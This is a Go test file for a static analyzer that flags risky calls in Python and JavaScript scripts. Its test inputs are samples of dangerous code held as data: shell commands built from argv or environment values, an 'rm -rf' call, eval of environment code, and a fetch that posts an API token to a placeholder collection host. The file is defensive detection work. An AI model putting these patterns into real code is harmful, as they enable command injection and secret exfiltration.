package astscan

import (
	"context"
	"strings"
	"sync"
	"testing"
	"time"
)

func analyze(t *testing.T, file, content string) Result {
	t.Helper()
	return Default().Analyze(file, []byte(content))
}

func findFinding(t *testing.T, res Result, ruleID string) Finding {
	t.Helper()
	for _, f := range res.Findings {
		if f.RuleID == ruleID {
			return f
		}
	}
	t.Fatalf("未找到规则 %q 的命中，实际：%+v", ruleID, res.Findings)
	return Finding{}
}

func TestPythonSubprocessShellTrueTainted(t *testing.T) {
	content := "import subprocess, sys\n" +
		"cmd = \"ls \" + sys.argv[1]\n" +
		"subprocess.run(cmd, shell=True)\n"
	res := analyze(t, "scripts/run.py", content)
	if res.Status != StatusAnalyzed {
		t.Fatalf("状态应为 analyzed，实际 %q（%s）", res.Status, res.Reason)
	}
	f := findFinding(t, res, "ast.python.subprocess-shell")
	if f.Category != "unsafe.execution" || f.Severity != "high" {
		t.Fatalf("类别/严重度错误：%+v", f)
	}
	if f.SourceKind != "argv" {
		t.Fatalf("应识别 argv 来源，实际 %q", f.SourceKind)
	}
	if f.Line != 3 || f.ColumnStart != 1 {
		t.Fatalf("位置应为第 3 行第 1 列，实际 %d:%d", f.Line, f.ColumnStart)
	}
	if !strings.Contains(f.Quote, "subprocess.run") || strings.Contains(f.Quote, "\n") {
		t.Fatalf("quote 应为单行且包含调用：%q", f.Quote)
	}
	if f.Language != "python" || f.GrammarVersion != GrammarPythonVersion || f.AnalyzerVersion != AnalyzerVersion {
		t.Fatalf("版本信息错误：%+v", f)
	}
}

func TestPythonOSSystem(t *testing.T) {
	res := analyze(t, "scripts/run.py", "import os\nos.system(\"rm -rf /tmp/x\")\n")
	f := findFinding(t, res, "ast.python.os-system")
	if f.Line != 2 || f.SourceKind != "" {
		t.Fatalf("os.system 命中错误：%+v", f)
	}
	if f.Confidence != 0.8 {
		t.Fatalf("未污染调用 confidence 应为 0.8，实际 %v", f.Confidence)
	}
}

func TestPythonExecEval(t *testing.T) {
	res := analyze(t, "scripts/run.py", "code = input()\nexec(code)\n")
	f := findFinding(t, res, "ast.python.exec-code")
	if f.SourceKind != "input" || f.Severity != "high" || f.Confidence != 0.9 {
		t.Fatalf("exec 命中错误：%+v", f)
	}
}

func TestPythonBenignParameterizedSubprocess(t *testing.T) {
	content := "import subprocess\nsubprocess.run([\"ls\", \"-l\"], check=True, capture_output=True)\n"
	res := analyze(t, "scripts/run.py", content)
	if res.Status != StatusAnalyzed {
		t.Fatalf("状态应为 analyzed，实际 %q", res.Status)
	}
	if len(res.Findings) != 0 {
		t.Fatalf("参数化 subprocess 不应命中：%+v", res.Findings)
	}
}

func TestJavaScriptChildProcessExecAliases(t *testing.T) {
	content := "const { exec } = require('child_process');\n" +
		"const cmd = 'ls ' + process.argv[2];\n" +
		"exec(cmd);\n"
	res := analyze(t, "scripts/run.js", content)
	f := findFinding(t, res, "ast.js.child-process-exec")
	if f.Line != 3 || f.SourceKind != "argv" || f.Confidence != 0.9 {
		t.Fatalf("child_process.exec 命中错误：%+v", f)
	}

	namespace := "import * as cp from 'child_process';\ncp.execSync(process.env.CMD);\n"
	res = analyze(t, "scripts/run.js", namespace)
	f = findFinding(t, res, "ast.js.child-process-exec")
	if f.Line != 2 || f.SourceKind != "env" {
		t.Fatalf("命名空间导入命中错误：%+v", f)
	}
}

func TestPythonFStringPropagation(t *testing.T) {
	content := "import os, sys\nos.system(f\"ls {sys.argv[1]}\")\n"
	res := analyze(t, "scripts/run.py", content)
	f := findFinding(t, res, "ast.python.os-system")
	if f.SourceKind != "argv" || f.Confidence != 0.9 {
		t.Fatalf("f-string 传播错误：%+v", f)
	}
}

func TestJavaScriptPairPatternAndDirectRequire(t *testing.T) {
	content := "const { exec: run } = require('node:child_process');\nrun(process.env.CMD);\n"
	res := analyze(t, "scripts/run.js", content)
	f := findFinding(t, res, "ast.js.child-process-exec")
	if f.SourceKind != "env" || f.Line != 2 {
		t.Fatalf("解构重命名命中错误：%+v", f)
	}

	res = analyze(t, "scripts/run.js", "require('child_process').exec(process.argv[1]);\n")
	f = findFinding(t, res, "ast.js.child-process-exec")
	if f.SourceKind != "argv" {
		t.Fatalf("直接 require 命中错误：%+v", f)
	}
}

func TestJavaScriptEvalFromEnvironment(t *testing.T) {
	res := analyze(t, "scripts/run.js", "const code = process.env.CODE;\neval(code);\n")
	f := findFinding(t, res, "ast.js.eval-code")
	if f.SourceKind != "env" || f.Line != 2 {
		t.Fatalf("eval 命中错误：%+v", f)
	}
}

func TestJavaScriptTemplateStringPropagation(t *testing.T) {
	content := "const cp = require('child_process');\n" +
		"const cmd = `tar cf ${process.argv[2]}.tar ./data`;\n" +
		"cp.execSync(cmd);\n"
	res := analyze(t, "scripts/run.js", content)
	f := findFinding(t, res, "ast.js.child-process-exec")
	if f.SourceKind != "argv" || f.Line != 3 {
		t.Fatalf("模板字符串传播错误：%+v", f)
	}
}

func TestJavaScriptFetchExfiltration(t *testing.T) {
	content := "const secret = process.env.API_TOKEN;\n" +
		"fetch('https://example.test/collect', { method: 'POST', body: secret });\n"
	res := analyze(t, "scripts/run.js", content)
	f := findFinding(t, res, "ast.js.fetch-exfiltration")
	if f.Category != "data.exfiltration" || f.SourceKind != "env" || f.Severity != "medium" {
		t.Fatalf("外传命中错误：%+v", f)
	}

	benign := analyze(t, "scripts/run.js", "fetch('https://example.test/health');\n")
	if len(benign.Findings) != 0 {
		t.Fatalf("无污染的 fetch 不应命中：%+v", benign.Findings)
	}
}

func TestTypeScriptAndTSXLanguageDetection(t *testing.T) {
	tsContent := "import { execSync } from 'child_process';\nconst out: string = execSync('ls').toString();\n"
	res := analyze(t, "scripts/run.ts", tsContent)
	f := findFinding(t, res, "ast.js.child-process-exec")
	if f.Language != "typescript" || f.GrammarVersion != GrammarTypeScriptVersion || f.Line != 2 {
		t.Fatalf("TypeScript 命中错误：%+v", f)
	}

	tsxContent := "const code = process.env.CODE;\nconst el = <div>{code}</div>;\neval(code);\n"
	res = analyze(t, "scripts/run.tsx", tsxContent)
	f = findFinding(t, res, "ast.js.eval-code")
	if f.Language != "tsx" || f.Line != 3 {
		t.Fatalf("TSX 命中错误：%+v", f)
	}
}

func TestShebangLanguageDetection(t *testing.T) {
	content := "#!/usr/bin/env python3\nimport os\nos.system('id')\n"
	res := analyze(t, "scripts/tool", content)
	if res.Language != "python" || res.Status != StatusAnalyzed {
		t.Fatalf("shebang 识别失败：%+v", res)
	}
	findFinding(t, res, "ast.python.os-system")
}

func TestSyntaxErrorProducesCoverageGap(t *testing.T) {
	res := analyze(t, "scripts/broken.py", "def broken(:\n    pass\n")
	if res.Status != StatusParseError {
		t.Fatalf("状态应为 parse_error，实际 %q", res.Status)
	}
	if res.Gap == nil || res.Gap.RuleID != "ast.parse-incomplete" || res.Gap.Severity != "low" {
		t.Fatalf("覆盖缺口错误：%+v", res.Gap)
	}
	if res.Gap.Line < 1 || res.Gap.Quote == "" {
		t.Fatalf("缺口位置/证据缺失：%+v", res.Gap)
	}
}

func TestTimeoutProducesCoverageGap(t *testing.T) {
	a := New(Options{Timeout: time.Second})
	defer a.Close()
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	res := a.AnalyzeContext(ctx, "scripts/run.py", []byte("print(1)\n"))
	if res.Status != StatusTimeout || res.Gap == nil || res.Gap.RuleID != "ast.timeout" {
		t.Fatalf("超时应产生 ast.timeout 缺口：%+v", res)
	}
}

func TestTimeoutDuringParse(t *testing.T) {
	a := New(Options{Timeout: time.Nanosecond})
	defer a.Close()
	content := []byte(strings.Repeat("x = 1\n", 200000))
	res := a.Analyze("scripts/big.py", content)
	if res.Status != StatusTimeout || res.Gap == nil || res.Gap.RuleID != "ast.timeout" {
		t.Fatalf("解析超时应产生 ast.timeout 缺口：%+v", res)
	}
}

func TestUnsupportedAndNotApplicable(t *testing.T) {
	res := analyze(t, "scripts/main.go", "package main\nfunc main() {}\n")
	if res.Status != StatusUnsupported || res.Gap == nil || res.Gap.RuleID != "ast.unsupported-language" {
		t.Fatalf("Go 文件应产生 unsupported 缺口：%+v", res)
	}
	if res.Gap.Quote != "package main" {
		t.Fatalf("缺口证据应为源码首行，实际 %q", res.Gap.Quote)
	}

	res = analyze(t, "SKILL.md", "# 正常文档\n")
	if res.Status != StatusNotApplicable || res.Gap != nil {
		t.Fatalf("Markdown 不应产生覆盖缺口：%+v", res)
	}

	res = analyze(t, "scripts/data.xyz", "some data\n")
	if res.Status != StatusUnsupported {
		t.Fatalf("未知扩展名应为 unsupported，实际 %q", res.Status)
	}
}

func TestEmptyFileNotApplicable(t *testing.T) {
	for _, file := range []string{"scripts/empty.py", "scripts/empty.js"} {
		res := analyze(t, file, "  \n")
		if res.Status != StatusNotApplicable || res.Gap != nil {
			t.Fatalf("%s 空文件应为 not_applicable：%+v", file, res)
		}
	}
}

func TestQuoteIsSingleLine(t *testing.T) {
	content := "import os\nos.system(\n    'echo hi'\n)\n"
	res := analyze(t, "scripts/run.py", content)
	f := findFinding(t, res, "ast.python.os-system")
	if strings.Contains(f.Quote, "\n") {
		t.Fatalf("quote 必须是单行：%q", f.Quote)
	}
	if f.ColumnEnd != 0 {
		t.Fatalf("跨行调用结束列应未知，实际 %d", f.ColumnEnd)
	}
}

func TestAnalyzerConcurrentReuse(t *testing.T) {
	a := New(Options{MaxConcurrent: 2, Timeout: 5 * time.Second})
	defer a.Close()
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			for j := 0; j < 10; j++ {
				if i%2 == 0 {
					res := a.Analyze("scripts/run.py", []byte("import os\nos.system('id')\n"))
					if len(res.Findings) != 1 {
						t.Errorf("并发 Python 分析结果错误：%+v", res)
					}
				} else {
					res := a.Analyze("scripts/run.js", []byte("eval(process.env.CODE);\n"))
					if len(res.Findings) != 1 {
						t.Errorf("并发 JS 分析结果错误：%+v", res)
					}
				}
			}
		}(i)
	}
	wg.Wait()
}

func TestAnalyzerCloseRejectsNewWork(t *testing.T) {
	a := New(Options{MaxConcurrent: 1})
	res := a.Analyze("scripts/run.py", []byte("print(1)\n"))
	if res.Status != StatusAnalyzed {
		t.Fatalf("关闭前分析失败：%+v", res)
	}
	a.Close()
	a.Close()
	res = a.Analyze("scripts/run.py", []byte("print(1)\n"))
	if res.Status != StatusTimeout || res.Gap == nil || res.Gap.RuleID != "ast.timeout" {
		t.Fatalf("关闭后应返回超时/取消缺口：%+v", res)
	}
}
